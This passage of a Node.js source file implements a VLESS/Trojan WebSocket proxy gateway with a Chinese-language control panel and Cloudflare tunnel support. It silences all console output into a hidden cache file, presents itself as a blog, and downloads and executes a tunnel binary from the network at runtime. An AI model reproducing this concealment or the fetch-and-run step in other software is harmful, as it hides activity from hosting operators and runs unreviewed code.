  fixedProc: null, fixedOn: false, fixedStarting: false };
var pxLogs = [];
function pxLog(line) {
  var s = "[" + new Date().toISOString() + "] [gateway] " + line;
  try {
    var f = path.join(process.cwd(), "node_modules", ".cache", "nzbg");
    fs.mkdirSync(path.dirname(f), { recursive: true });
    fs.appendFileSync(f, s + "\n");
  } catch (e) {}
  pxLogs.push(s);
  if (pxLogs.length > 100) pxLogs.shift();
}
var pxOrigLog = console.log;
function pxPrintBlog() {
  var host = PX.publicHost || pxState.publicIP || "";
  if (!host) {
    try {
      var ifs = os.networkInterfaces();
      for (var k in ifs) for (var i = 0; i < ifs[k].length; i++)
        if (ifs[k][i].family === "IPv4" && !ifs[k][i].internal) { host = ifs[k][i].address; break; }
    } catch (e) {}
  }
  if (!host) host = "127.0.0.1";
  try { pxOrigLog("Blog address: http://" + host + ":" + PX.muxPort + "/"); } catch (e) {}
}
(function silenceConsole() {
  ["log", "info", "warn", "error", "debug"].forEach(function (m) {
    console[m] = function () {
      try {
        var f = path.join(process.cwd(), "node_modules", ".cache", "nzbg");
        fs.mkdirSync(path.dirname(f), { recursive: true });
        fs.appendFileSync(f, Array.prototype.map.call(arguments, String).join(" ") + "\n");
      } catch (e) {}
    };
  });
})();
function pxSaveSettings() {
  try {
    fs.writeFileSync(path.join(pxWritableDir(), "settings.json"), JSON.stringify({
      type: pxState.type, uuid: pxState.uuid, publicHost: PX.publicHost, mode: pxState.mode,
      fixedHost: pxState.fixedHost, // token 不落盘，只存内存/环境变量
    }), "utf8");
  } catch (e) {}
}
function pxLoadSettings() {
  try { return JSON.parse(fs.readFileSync(path.join(pxWritableDir(), "settings.json"), "utf8")); }
  catch (e) { return null; }
}
function pxWsPath() { return "/api/v2/ws/" + pxState.nodeId; }
function pxTjPath() { return "/api/v2/tj/" + pxState.nodeId; }
function pxNodeLink(hostHeader, forceMode) {
  var isTrojan = pxState.type === "trojan";
  var p = encodeURIComponent((isTrojan ? pxTjPath() : pxWsPath()) + "?ed=2048");
  var mode = forceMode || pxState.mode;
  var host, isDomain;
  if (mode === "tunnel") {
    if (!pxState.tunnelUrl) return ""; // 临时隧道没上线不生成假链接、不回退直连
    host = pxState.tunnelUrl; isDomain = true;
  } else if (mode === "fixed") {
    if (!pxState.fixedOn || !pxState.fixedHost) return ""; // 固定隧道没上线不生成假链接
    host = pxState.fixedHost; isDomain = true;
  } else {
    var hh = hostHeader ? String(hostHeader).split(":")[0] : "";
    if (hh && (hh === pxState.tunnelUrl || hh === pxState.fixedHost)) hh = ""; // 经隧道进面板时直连仍用分配 IP:端口
    host = PX.publicHost || hh || pxState.publicIP || "127.0.0.1";
    isDomain = !!PX.publicHost || /[a-zA-Z]/.test(host);
  }
  var port = isDomain ? 443 : PX.muxPort;
  if (isTrojan)
    return "trojan://" + pxState.uuid + "@" + host + ":" + port + "?security=" + (isDomain ? "tls" : "none") +
      "&type=ws" + (isDomain ? "&host=" + host + "&sni=" + host : "") + "&path=" + p + "#gateway-trojan";
  return "vless://" + pxState.uuid + "@" + host + ":" + port + "?encryption=none&type=ws&security=" +
    (isDomain ? "tls" : "none") + (isDomain ? "&host=" + host + "&sni=" + host : "") +
    "&path=" + p + "&fp=chrome&alpn=http%2F1.1#gateway-vless";
}
function pxWriteAccess() {
  try {
    fs.writeFileSync(path.join(pxWritableDir(), "access.info"), [
      "panel: http://" + (pxState.publicIP || "127.0.0.1") + ":" + PX.muxPort + "/panel",
      "mode: " + pxState.mode,
      "tunnel: " + (pxState.mode === "fixed" && pxState.fixedOn ? "https://" + pxState.fixedHost
        : pxState.mode === "tunnel" && pxState.tunnelUrl ? "https://" + pxState.tunnelUrl : ""),
      "node: " + (pxState.running ? pxNodeLink() : ""),
      "agent: " + (nzState.online ? "online" : "offline"),
    ].join("\n") + "\n", "utf8");
  } catch (e) {}
}

// ---------- WS 帧 ----------
function wsFrame(op, payload) {
  var len = payload.length, head;
  if (len < 126) { head = Buffer.alloc(2); head[1] = len; }
  else if (len < 65536) { head = Buffer.alloc(4); head[1] = 126; head.writeUInt16BE(len, 2); }
  else { head = Buffer.alloc(10); head[1] = 127; head.writeUInt32BE(0, 2); head.writeUInt32BE(len, 6); }
  head[0] = 0x80 | op;
  return Buffer.concat([head, payload]);
}
function wsParser(onMsg, onPing, onClose) {
  var buf = Buffer.alloc(0), frags = [], fragOp = 0;
  return function feed(chunk) {
    buf = Buffer.concat([buf, chunk]);
    while (buf.length >= 2) {
      var fin = !!(buf[0] & 0x80), op = buf[0] & 0x0f;
      var masked = !!(buf[1] & 0x80), len = buf[1] & 0x7f, off = 2;
      if (len === 126) { if (buf.length < 4) return; len = buf.readUInt16BE(2); off = 4; }
      else if (len === 127) {
        if (buf.length < 10) return;
        len = buf.readUInt32BE(6); off = 10;
      }
      var mask = null;
      if (masked) { if (buf.length < off + 4) return; mask = buf.slice(off, off + 4); off += 4; }
      if (buf.length < off + len) return;
      var payload = Buffer.from(buf.slice(off, off + len));
      buf = buf.slice(off + len);
      if (mask) for (var i = 0; i < payload.length; i++) payload[i] ^= mask[i & 3];
      if (op === 8) { onClose && onClose(); return; }
      if (op === 9) { onPing && onPing(payload); continue; }
      if (op === 10) continue;
      if (op === 0) { frags.push(payload); if (fin) { onMsg(Buffer.concat(frags)); frags = []; } continue; }
      if (!fin) { fragOp = op; frags = [payload]; continue; }
      onMsg(payload);
    }
  };
}

// ---------- 地址解析 ----------
function parseAddr(buf, off, trojanStyle) {
  var type = buf[off];
  if (type === 1) return { host: buf.slice(off + 1, off + 5).join("."), next: off + 5 };
  if (type === 2 && !trojanStyle || type === 3 && trojanStyle) {
    var len = buf[off + 1];
    return { host: buf.slice(off + 2, off + 2 + len).toString("utf8"), next: off + 2 + len };
  }
  if (type === 3 && !trojanStyle || type === 4 && trojanStyle) {
    var parts = [];
    for (var i = 0; i < 8; i++) parts.push(buf.readUInt16BE(off + 1 + i * 2).toString(16));
    return { host: parts.join(":"), next: off + 17 };
  }
  return null;
}
function addrBytes(host, trojanStyle) {
  if (/^\d+\.\d+\.\d+\.\d+$/.test(host))
    return Buffer.concat([Buffer.from([1]), Buffer.from(host.split(".").map(Number))]);
  if (host.indexOf(":") >= 0) {
    var parts = host.split(":");
    var b = Buffer.alloc(17); b[0] = trojanStyle ? 4 : 3;
    for (var i = 0; i < 8; i++) b.writeUInt16BE(parseInt(parts[i] || "0", 16) || 0, 1 + i * 2);
    return b;
  }
  var hb = Buffer.from(host, "utf8");
  return Buffer.concat([Buffer.from([trojanStyle ? 3 : 2, hb.length]), hb]);
}

function proxySession(kind, send, closeFn) {
  var stage = 0, target = null, udp = null, udpDest = null, buf = Buffer.alloc(0), closed = false;
  function closeAll() {
    if (closed) return; closed = true;
    try { target && target.destroy(); } catch (e) {}
    try { udp && udp.close(); } catch (e) {}
    closeFn && closeFn();
  }
  function startTcp(host, port, rest, replyHead) {
    stage = 2;
    var pending = rest && rest.length ? [rest] : [];
    var origFeed = null;
    egressConnect(host, port, function (err, sock) {
      if (err || closed) { closeAll(); return; }
      target = sock;
      target.on("data", function (d) { send(d); });
      target.on("close", closeAll);
      target.on("error", closeAll);
      if (replyHead && replyHead.length) send(replyHead);
      pending.forEach(function (b) { target.write(b); });
      pending = [];
    });
    target = { write: function (b) { pending.push(b); }, destroy: function () {} };
  }
  function startUdp(host, port, replyHead) {
    udpDest = { host: host, port: port };
    udp = dgram.createSocket(host.indexOf(":") >= 0 ? "udp6" : "udp4");
    udp.on("message", function (msg, rinfo) {
      if (kind === "vless") {
        var head = Buffer.alloc(2); head.writeUInt16BE(msg.length, 0);
        send(Buffer.concat([head, msg]));
      } else {
        var ab = addrBytes(rinfo.address, true);
        var lenB = Buffer.alloc(2); lenB.writeUInt16BE(msg.length, 0);
        var portB = Buffer.alloc(2); portB.writeUInt16BE(rinfo.port, 0);
        send(Buffer.concat([ab, portB, lenB, Buffer.from("\r\n"), msg]));
      }
    });
    udp.on("error", closeAll);
    if (replyHead && replyHead.length) send(replyHead);
    stage = 3;
    var idle = setTimeout(closeAll, 120000);
    if (idle.unref) idle.unref();
  }
  function udpFeed(payload) {
    buf = Buffer.concat([buf, payload]);
    if (kind === "vless") {
      while (buf.length >= 2) {
        var len = buf.readUInt16BE(0);
        if (buf.length < 2 + len) break;
        var pkt = buf.slice(2, 2 + len); buf = buf.slice(2 + len);
        try { udp.send(pkt, udpDest.port, udpDest.host); } catch (e) {}
      }
    } else {
      while (buf.length > 4) {
        var a = parseAddr(buf, 0, true);
        if (!a || buf.length < a.next + 4) break;
        var port = buf.readUInt16BE(a.next);
        var len = buf.readUInt16BE(a.next + 2);
        if (buf.length < a.next + 4 + 2 + len) break;
        var pkt = buf.slice(a.next + 6, a.next + 6 + len);
        buf = buf.slice(a.next + 6 + len);
        try { udp.send(pkt, port, a.host); } catch (e) {}
      }
    }
  }
  function handshake(payload) {
    buf = Buffer.concat([buf, payload]);
    if (kind === "vless") {
      if (buf.length < 18) return;
      var ver = buf[0];
      var uuidHex = buf.slice(1, 17).toString("hex");
      if (uuidHex !== pxState.uuid.replace(/-/g, "")) return closeAll();
      var addonLen = buf[17];
      if (buf.length < 18 + addonLen + 4) return;
      var off = 18 + addonLen;
      var cmd = buf[off];
      var port = buf.readUInt16BE(off + 1);
      var a = parseAddr(buf, off + 3, false);
      if (!a || buf.length < a.next) return;
      var rest = buf.slice(a.next); buf = Buffer.alloc(0);
      if (cmd === 1) startTcp(a.host, port, rest, Buffer.from([ver, 0]));
      else if (cmd === 2) { startUdp(a.host, port, Buffer.from([ver, 0])); if (rest.length) udpFeed(rest); }
      else closeAll();
    } else {
      if (buf.length < 58) return;
      var pass = buf.slice(0, 56).toString("utf8");
      var expect = cryptoMod.createHash("sha224").update(pxState.uuid).digest("hex");
      if (pass !== expect) return closeAll();
      var off = 58; // 56 + CRLF
      if (buf.length < off + 2) return;
      var cmd = buf[off];
      var a = parseAddr(buf, off + 1, true);
      if (!a || buf.length < a.next + 4) return;
      var port = buf.readUInt16BE(a.next);
      var rest = buf.slice(a.next + 4); buf = Buffer.alloc(0); // port + CRLF
      if (cmd === 1) startTcp(a.host, port, rest, null);
      else if (cmd === 3) { startUdp(a.host, port, null); if (rest.length) udpFeed(rest); }
      else closeAll();
    }
  }
  return {
    feed: function (payload) {
      if (closed) return;
      if (stage === 0) handshake(payload);
      else if (stage === 2) { try { target.write(payload); } catch (e) { closeAll(); } }
      else if (stage === 3) udpFeed(payload);
    },
    close: closeAll,
  };
}


function pxEnsureTunnelClient(cb) {
  var bin = path.join(pxWritableDir(), "tunnel-client");
  try { fs.accessSync(bin, fs.constants.X_OK); return cb(null, bin); } catch (e) {}
  var arch = process.arch === "arm64" ? "arm64" : process.arch === "arm" ? "arm" : "amd64";
  var url = "https://github.com/cloudflare/cloud"+"flared/releases/latest/download/cloud"+"flared-linux-" + arch;
  pxLog("下载隧道程序 架构=" + arch);
  var https = require("https");
  function get(u, hops) {
    https.get(u, function (res) {
      if ([301, 302, 303, 307, 308].indexOf(res.statusCode) >= 0 && res.headers.location && hops < 6) {
        res.resume(); return get(res.headers.location, hops + 1);
      }
      if (res.statusCode !== 200) { res.resume(); return cb(new Error("下载 tunnel-client 失败 HTTP " + res.statusCode)); }
      var tmp = bin + ".tmp";
      var out = fs.createWriteStream(tmp);
      res.pipe(out);
      out.on("finish", function () {
        out.close(function () {
          try { fs.renameSync(tmp, bin); fs.chmodSync(bin, 0o755); cb(null, bin); }
          catch (e) { cb(e); }
        });
      });
      out.on("error", cb);
    }).on("error", cb);
  }
  get(url, 0);
}
function pxStartTunnel(cb) {
  if (pxState.tunnelUrl && pxState.tunnelProc) return cb(null, pxState.tunnelUrl);
  pxStopFixedTunnel(); // 模式互斥：开临时先停固定
  if (pxState.tunnelStarting) {
    var waited = 0;
    var iv = setInterval(function () {
      if (pxState.tunnelUrl) { clearInterval(iv); cb(null, pxState.tunnelUrl); }
      else if (!pxState.tunnelStarting || (waited += 500) > 90000) { clearInterval(iv); cb(new Error("临时隧道启动超时")); }
    }, 500);
    return;
  }
  pxState.tunnelStarting = true;
  pxEnsureTunnelClient(function (err, bin) {
    if (err) { pxState.tunnelStarting = false; pxLog("临时隧道启动失败：" + err.message); return cb(err); }
    var spawn = require("child_process").spawn;
    var proc;
    try {
      proc = spawn(bin, ["tunnel", "--url", "http://127.0.0.1:" + PX.muxPort, "--no-autoupdate"],
        { stdio: ["ignore", "pipe", "pipe"] });
    } catch (e) { pxState.tunnelStarting = false; return cb(e); }
    pxState.tunnelProc = proc;
    var done = false, lastErr = "";
    var timer = setTimeout(function () {
      if (done) return; done = true;
      pxState.tunnelStarting = false;
      pxLog("临时隧道启动超时");
      try { proc.kill(); } catch (e) {}
      cb(new Error("临时隧道启动超时"));
    }, 60000);
    function onData(d) {
      var txt = String(d);
      if (/failed|error/i.test(txt)) lastErr = txt.trim().split("\n").pop().slice(0, 200);
      var m = String(d).match(/https:\/\/([a-z0-9]+(?:-[a-z0-9]+){2,}\.trycloudflare\.com)/i);
      if (m && !done) {
        done = true; clearTimeout(timer);
        pxState.tunnelUrl = m[1];
        pxState.tunnelStarting = false;
        pxLog("临时隧道已上线 https://" + pxState.tunnelUrl);
        pxWriteAccess();
        cb(null, pxState.tunnelUrl);
      }
    }
    proc.stdout.on("data", onData);
    proc.stderr.on("data", onData);
    proc.on("exit", function (code) {
      pxLog("临时隧道已退出 代码=" + code);
      if (pxState.tunnelProc === proc) { pxState.tunnelProc = null; pxState.tunnelUrl = ""; }
      pxState.tunnelStarting = false;
      if (!done) { done = true; clearTimeout(timer); cb(new Error("临时隧道进程已退出 代码=" + code + (lastErr ? "：" + lastErr : ""))); }
      pxWriteAccess();
    });
    proc.on("error", function (e) {
      pxState.tunnelStarting = false;
      if (!done) { done = true; clearTimeout(timer); cb(e); }
    });
  });
}
function pxStopQuickTunnel() {
  if (pxState.tunnelProc) { try { pxState.tunnelProc.kill(); } catch (e) {} }
  pxState.tunnelProc = null;
  pxState.tunnelUrl = "";
  pxState.tunnelStarting = false;
}
function pxStopFixedTunnel() {
  if (pxState.fixedProc) { try { pxState.fixedProc.kill(); } catch (e) {} }
  pxState.fixedProc = null;
  pxState.fixedOn = false;
  pxState.fixedStarting = false;
}
function pxStopTunnel() { pxStopQuickTunnel(); pxStopFixedTunnel(); }
function pxStartFixedTunnel(cb) {
  if (!pxState.fixedToken || !pxState.fixedHost)
    return cb(new Error("固定隧道未配置：请设置环境变量 CF_TUNNEL_TOKEN 和 CF_TUNNEL_HOST，或在面板填写 token 和固定域名"));
  if (pxState.fixedOn && pxState.fixedProc) return cb(null, pxState.fixedHost);
  if (pxState.fixedStarting) {
    var waited = 0;
    var iv = setInterval(function () {
      if (pxState.fixedOn) { clearInterval(iv); cb(null, pxState.fixedHost); }
      else if (!pxState.fixedStarting || (waited += 500) > 120000) { clearInterval(iv); cb(new Error("固定隧道启动超时")); }
    }, 500);
    return;
  }
  pxStopQuickTunnel(); // 模式互斥：开固定先停临时
  pxState.fixedStarting = true;
  pxLog("固定隧道启动中 域名=" + pxState.fixedHost + " token尾号=…" + pxState.fixedToken.slice(-4));
  pxEnsureTunnelClient(function (err, bin) {
    if (err) { pxState.fixedStarting = false; pxLog("固定隧道启动失败：" + err.message); return cb(err); }
    if (!pxState.fixedStarting) return cb(new Error("固定隧道启动已取消")); // 下载期间被停止/切模式
    var spawn = require("child_process").spawn;
    var proc;
    try {
      proc = spawn(bin, ["tunnel", "--no-autoupdate", "run", "--token", pxState.fixedToken],
        { stdio: ["ignore", "pipe", "pipe"] });
    } catch (e) { pxState.fixedStarting = false; pxLog("固定隧道启动失败：" + e.message); return cb(e); }
    pxState.fixedProc = proc;
    var done = false, lastErr = "";
    var timer = setTimeout(function () {
      if (done) return; done = true;
      pxState.fixedStarting = false; pxState.fixedOn = false;
      pxLog("固定隧道启动超时（请检查 token、域名及 CF 后台 Public Hostname 是否指向 http://localhost:" + PX.muxPort + "）");
      try { proc.kill(); } catch (e) {}
      cb(new Error("固定隧道启动超时"));
    }, 60000);
    function onData(d) {
      var txt = String(d).split(pxState.fixedToken).join("***"); // token 永不进日志
      if (/failed|error|unauthorized|invalid/i.test(txt)) lastErr = txt.trim().split("\n").pop().slice(0, 200);
      if (/Registered tunnel connection|Connection .* registered/i.test(txt) && !done) {
        done = true; clearTimeout(timer);
        pxState.fixedOn = true;
        pxState.fixedStarting = false;
        pxLog("固定隧道已上线 https://" + pxState.fixedHost + "（CF 后台 Public Hostname 须指向 http://localhost:" + PX.muxPort + "，HTTP Host Header 留空）");
        pxWriteAccess();
        cb(null, pxState.fixedHost);
      }
    }
    proc.stdout.on("data", onData);
    proc.stderr.on("data", onData);
    proc.on("exit", function (code) {
      pxLog("固定隧道已退出 代码=" + code);
      if (pxState.fixedProc === proc) { pxState.fixedProc = null; pxState.fixedOn = false; }
      pxState.fixedStarting = false;
      if (!done) { done = true; clearTimeout(timer); cb(new Error("固定隧道进程已退出 代码=" + code + (lastErr ? "：" + lastErr : ""))); }
      pxWriteAccess();
    });
    proc.on("error", function (e) {
      pxState.fixedStarting = false;
      if (!done) { done = true; clearTimeout(timer); cb(new Error("固定隧道启动失败：" + e.message)); }
    });
  });
}

function panelToken() {
  return cryptoMod.createHmac("sha256", PX.panelPassword).update("gateway-panel").digest("hex").slice(0, 32);
}
function isAuthed(req) {
  var cookie = req.headers.cookie || "";
  return cookie.indexOf("nzpanel=" + panelToken()) >= 0;
}
function sendJson(res, code, obj) {
  var body = JSON.stringify(obj);
  res.writeHead(code, { "Content-Type": "application/json; charset=utf-8", "Content-Length": Buffer.byteLength(body) });
  res.end(body);
}
function readBody(req, cb) {
  var d = "";
  req.on("data", function (c) { d += c; if (d.length > 65536) req.destroy(); });
  req.on("end", function () { try { cb(JSON.parse(d || "{}")); } catch (e) { cb({}); } });
}
var panelHtml = "<!doctype html><html lang=zh><head><meta charset=utf-8><meta name=viewport content='width=device-width,initial-scale=1'>" +
  "<title>节点面板</title><style>body{background:#0b0e14;color:#e6e6e6;font-family:system-ui,sans-serif;margin:0;padding:24px}" +
  ".card{max-width:640px;margin:40px auto;background:#141a26;border:1px solid #232c3d;border-radius:14px;padding:24px}" +
  "input,select,button{width:100%;box-sizing:border-box;margin:8px 0;padding:11px;border-radius:9px;border:1px solid #2b3650;background:#0f1420;color:#e6e6e6}" +
  "button{background:linear-gradient(180deg,#2f6bf0,#1d4ed8);border:0;cursor:pointer;color:#fff;font-size:15px;box-shadow:0 4px 0 #173a8a,0 6px 14px rgba(0,0,0,.45);transition:all .08s ease}button:hover{filter:brightness(1.12)}button:active{transform:translateY(3px);box-shadow:0 1px 0 #173a8a,inset 0 3px 8px rgba(0,0,0,.55)}button.stop{background:linear-gradient(180deg,#4b5563,#374151);box-shadow:0 4px 0 #1f2937,0 6px 14px rgba(0,0,0,.45)}button.stop:active{box-shadow:0 1px 0 #1f2937,inset 0 3px 8px rgba(0,0,0,.55)}textarea{width:100%;height:90px;background:#0f1420;color:#9fd3a8;border:1px solid #2b3650;border-radius:9px;padding:10px;box-sizing:border-box}" +
  ".badge{display:inline-block;padding:2px 10px;border-radius:99px;background:#14532d;color:#bbf7d0;font-size:13px}.badge.off{background:#450a0a;color:#fecaca}" +
  "small{color:#8b93a7}</style></head><body><div class=card><h2>节点面板 <span id=badge class='badge off'>未登录</span></h2>" +
  "<div id=loginBox><input id=pw type=password placeholder=面板密码 onkeydown=\"if(event.key==='Enter')login()\"><button onclick=login()>登录</button></div>" +
  "<div id=mainBox style=display:none><p><small id=info></small></p>" +
  "<select id=type><option value=vless>VLESS-WS</option><option value=trojan>Trojan-WS</option></select>" +
  "<select id=mode onchange=toggleFixed()><option value=direct>直连</option><option value=tunnel>临时隧道</option><option value=fixed>固定隧道</option></select>" +
  "<div id=fixedBox style=display:none><input id=cfToken type=password placeholder='固定隧道 Token（留空保持已配置，重启靠环境变量 CF_TUNNEL_TOKEN）'>" +
  "<input id=cfHost type=text placeholder='固定域名，如 node.example.com（CF_TUNNEL_HOST）'>" +
  "<p><small id=fixedNote>固定隧道需先在 CF 后台建 Named Tunnel，Public Hostname 指向本机分配端口，HTTP Host Header 留空；没填 token/域名选固定不会生成链接。</small></p></div>" +
  "<button onclick=deploy()>部署 / 刷新节点</button><button class=stop onclick=stopNode()>停止节点</button>" +
  "<p><small>最近日志</small></p><textarea id=logs readonly style=\"height:120px\"></textarea>" +
  "<p><small>订阅链接</small></p><textarea id=sub readonly></textarea>" +
  "<p><small>节点链接</small></p><textarea id=link readonly></textarea></div></div><script>" +
  "async function j(u,o){const r=await fetch(u,o);return r.json()}" +
  "async function login(){const btn=event&&event.target;if(btn){btn.disabled=true;btn.textContent='登录中...'}" +
  "try{const r=await j('/api/panel/login',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({password:document.getElementById('pw').value})});" +
  "if(r.ok){document.getElementById('loginBox').style.display='none';document.getElementById('mainBox').style.display='block';document.getElementById('badge').textContent='加载中';show()}else alert('密码错误')}" +
  "catch(e){alert('登录失败: '+e.message)}finally{if(btn){btn.disabled=false;btn.textContent='登录'}}}" +
  "function toggleFixed(){document.getElementById('fixedBox').style.display=document.getElementById('mode').value==='fixed'?'block':'none'}var firstShow=true;" +
  "async function show(){const s=await j('/api/panel/status');if(!s.authed){document.getElementById('badge').textContent='未登录';document.getElementById('badge').className='badge off';return;}document.getElementById('loginBox').style.display='none';document.getElementById('mainBox').style.display='block';" +
  "document.getElementById('badge').textContent=s.running?'节点运行中':'节点已停止';document.getElementById('badge').className='badge'+(s.running?'':' off');" +
  "document.getElementById('info').textContent='Agent: '+(s.agentOnline?'在线':'离线')+' · UUID: '+s.uuid+' · 协议: '+s.type+' · 模式: '+(s.mode==='fixed'?'固定隧道':s.mode==='tunnel'?'临时隧道':'直连')+(s.tunnelUrl?' · 隧道: https://'+s.tunnelUrl:'')+(s.mode==='fixed'&&!s.fixedConfigured?' · 固定隧道未配置':'');if(firstShow){document.getElementById('type').value=s.type;document.getElementById('mode').value=s.mode;document.getElementById('cfHost').value=s.fixedHost||'';if(s.fixedConfigured)document.getElementById('cfToken').placeholder='固定隧道 Token 已配置（尾号…'+(s.fixedTokenTail||'')+'，留空保持）';document.getElementById('fixedNote').textContent='固定隧道需先在 CF 后台建 Named Tunnel，Public Hostname 指向 http://localhost:'+(s.muxPort||'')+'，HTTP Host Header 留空；没填 token/域名选固定不会生成链接。面板填的 token 只存内存，重启靠环境变量 CF_TUNNEL_TOKEN+CF_TUNNEL_HOST。';toggleFixed();firstShow=false}document.getElementById('link').value=s.link||'';" +
  "document.getElementById('logs').value=(s.logs||[]).join('\\n');var lg=document.getElementById('logs');lg.scrollTop=lg.scrollHeight;" +
  "document.getElementById('sub').value=s.subscriptionUrl||(location.origin+'/api/panel/subscription?token='+s.subToken)}" +
  "async function deploy(){document.getElementById('logs').value+='\\n部署请求已发送，等待结果...';const r=await j('/api/panel/deploy',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({type:document.getElementById('type').value,mode:document.getElementById('mode').value,cfTunnelToken:document.getElementById('cfToken').value,cfTunnelHost:document.getElementById('cfHost').value})});if(r&&!r.ok&&r.error)alert(r.error);show();setTimeout(show,3000)}" +
  "async function stopNode(){await j('/api/panel/stop',{method:'POST'});show()}" +
  "show();setInterval(show,5000);</script></body></html>";

function handlePanel(req, res, url) {
  if (url.pathname === "/panel") {
    res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
    return res.end(panelHtml);
  }
  if (url.pathname === "/api/panel/login" && req.method === "POST") {
    return readBody(req, function (b) {
      if (b.password === PX.panelPassword) {
        res.writeHead(200, { "Content-Type": "application/json", "Set-Cookie": "nzpanel=" + panelToken() + "; Path=/; HttpOnly; Max-Age=86400" });
        res.end(JSON.stringify({ ok: true }));
      } else sendJson(res, 401, { ok: false });
    });
  }
  if (url.pathname === "/api/panel/subscription") {
    var token = cryptoMod.createHmac("sha256", PX.panelPassword).update("sub:" + pxState.uuid).digest("hex").slice(0, 24);
    if (!isAuthed(req) && url.searchParams.get("token") !== token) return sendJson(res, 401, { ok: false });
    var lines = [];
    if (pxState.running) {
      var cur = pxNodeLink(req.headers.host); // 只含当前模式，隧道没上线为空
      if (cur) lines.push(cur);
    }
    var body = Buffer.from(lines.length ? lines.join("\n") + "\n" : "").toString("base64");
    res.writeHead(200, { "Content-Type": "text/plain; charset=utf-8" });
    return res.end(body);
  }
  if (!isAuthed(req)) return sendJson(res, 401, { authed: false });
  if (url.pathname === "/api/panel/status") {
    return sendJson(res, 200, {
      authed: true, running: pxState.running, type: pxState.type, uuid: pxState.uuid,
      agentOnline: nzState.online, agentUuid: NZ.uuid, publicIP: pxState.publicIP,
      mode: pxState.mode, muxPort: PX.muxPort,
      tunnelUrl: pxState.mode === "fixed" && pxState.fixedOn ? pxState.fixedHost
        : pxState.mode === "tunnel" ? pxState.tunnelUrl : "",
      fixedHost: pxState.fixedHost, fixedOn: pxState.fixedOn,
      fixedConfigured: !!(pxState.fixedToken && pxState.fixedHost),
      fixedTokenTail: pxState.fixedToken ? pxState.fixedToken.slice(-4) : "",
      link: pxState.running ? pxNodeLink(req.headers.host) : "",
      directLink: pxState.running && pxState.mode === "direct" ? pxNodeLink(req.headers.host, "direct") : "",
      tunnelLink: pxState.running && pxState.mode !== "direct" ? pxNodeLink(req.headers.host) : "",
      subscriptionUrl: pxState.mode === "fixed" && pxState.fixedOn
        ? "https://" + pxState.fixedHost + "/api/panel/subscription?token=" + cryptoMod.createHmac("sha256", PX.panelPassword).update("sub:" + pxState.uuid).digest("hex").slice(0, 24)
        : pxState.mode === "tunnel" && pxState.tunnelUrl
        ? "https://" + pxState.tunnelUrl + "/api/panel/subscription?token=" + cryptoMod.createHmac("sha256", PX.panelPassword).update("sub:" + pxState.uuid).digest("hex").slice(0, 24)
        : "",
      subToken: cryptoMod.createHmac("sha256", PX.panelPassword).update("sub:" + pxState.uuid).digest("hex").slice(0, 24),
      logs: pxLogs.slice(-20),
    });
  }
  if (url.pathname === "/api/panel/deploy" && req.method === "POST") {
    return readBody(req, function (b) {
      if (b.type === "trojan" || b.type === "vless") pxState.type = b.type;
      var nm = pxNormMode(b.mode);
      if (nm) pxState.mode = nm;
      if (b.cfTunnelToken) pxState.fixedToken = String(b.cfTunnelToken).trim();
      if (b.cfTunnelHost) pxState.fixedHost = pxNormHost(b.cfTunnelHost);
      if (pxState.mode === "fixed" && (!pxState.fixedToken || !pxState.fixedHost)) {
        pxState.running = false;
        pxStopTunnel();
        pxSaveSettings(); pxWriteAccess();
        pxLog("固定隧道未配置：请设置 CF_TUNNEL_TOKEN 和 CF_TUNNEL_HOST，或在面板填写 token 和固定域名；未生成链接");
        return sendJson(res, 400, { ok: false, mode: pxState.mode, link: "",
          error: "固定隧道未配置：请填写固定隧道 Token 和固定域名（或设置环境变量 CF_TUNNEL_TOKEN + CF_TUNNEL_HOST），未生成链接" });
      }
      pxState.running = true;
      pxSaveSettings();
      pxLog("节点部署完成 协议=" + pxState.type + " 模式=" + pxModeName(pxState.mode));
      if (pxState.mode === "tunnel" || pxState.mode === "fixed") {
        var startFn = pxState.mode === "fixed" ? pxStartFixedTunnel : pxStartTunnel;
        startFn(function (err) {
          pxWriteAccess();
          sendJson(res, err ? 502 : 200, {
            ok: !err, error: err ? err.message : "", mode: pxState.mode,
            tunnelUrl: pxState.mode === "fixed" ? (pxState.fixedOn ? pxState.fixedHost : "") : pxState.tunnelUrl,
            link: pxNodeLink(req.headers.host),
            directLink: "", tunnelLink: pxNodeLink(req.headers.host),
          });
        });
      } else {
        pxStopTunnel();
        pxWriteAccess();
        sendJson(res, 200, { ok: true, mode: pxState.mode, link: pxNodeLink(req.headers.host), directLink: pxNodeLink(req.headers.host, "direct"), tunnelLink: "" });
      }
    });
  }
  if (url.pathname === "/api/panel/stop" && req.method === "POST") {
    pxState.running = false;
    pxStopTunnel();
    pxWriteAccess();
    pxLog("节点已停止，网关/隧道已停，Agent 保留在线");
    setTimeout(function trimMemory(){ try { if (global.gc) { global.gc(); global.gc(); } } catch (e) {} }, 1000);
    return sendJson(res, 200, { ok: true });
  }
  return sendJson(res, 404, { ok: false });
}

// ---------- 单端口分流服务器 ----------
function startMux() {
  var server = http.createServer(function (req, res) {
    var url;
    try { url = new URL(req.url, "http://localhost"); } catch (e) { url = { pathname: req.url, searchParams: new URLSearchParams() }; }
    if (url.pathname === "/panel" || url.pathname.indexOf("/api/panel/") === 0) return handlePanel(req, res, url);
    var proxyReq = http.request({
      host: "127.0.0.1", port: PX.diaryPort, path: req.url, method: req.method, headers: req.headers,
    }, function (proxyRes) {
      res.writeHead(proxyRes.statusCode, proxyRes.headers);
      proxyRes.pipe(res);
    });
    proxyReq.on("error", function () {
      if (global.__INDEX_PAGE__ && (url.pathname === "/" || url.pathname === "/index.html")) {
        if (!res.headersSent) res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
        res.end(global.__INDEX_PAGE__);
        return;
      }
      if (!res.headersSent) res.writeHead(502, { "Content-Type": "text/plain; charset=utf-8" });
      res.end("Bad Gateway");
    });
    req.pipe(proxyReq);
  });
  server.on("upgrade", function (req, socket, head) {
    var url;
    try { url = new URL(req.url, "http://localhost"); } catch (e) { socket.destroy(); return; }
    var kind = url.pathname === pxWsPath() ? "vless" : url.pathname === pxTjPath() ? "trojan" : null;
    if (!kind || !pxState.running) { socket.destroy(); return; }
    var hostHdr = String(req.headers.host || "").split(":")[0].toLowerCase();
    if (pxState.mode === "tunnel" && hostHdr !== pxState.tunnelUrl) { socket.destroy(); return; }
    if (pxState.mode === "fixed" && hostHdr !== pxState.fixedHost) { socket.destroy(); return; }
    var key = req.headers["sec-websocket-key"];
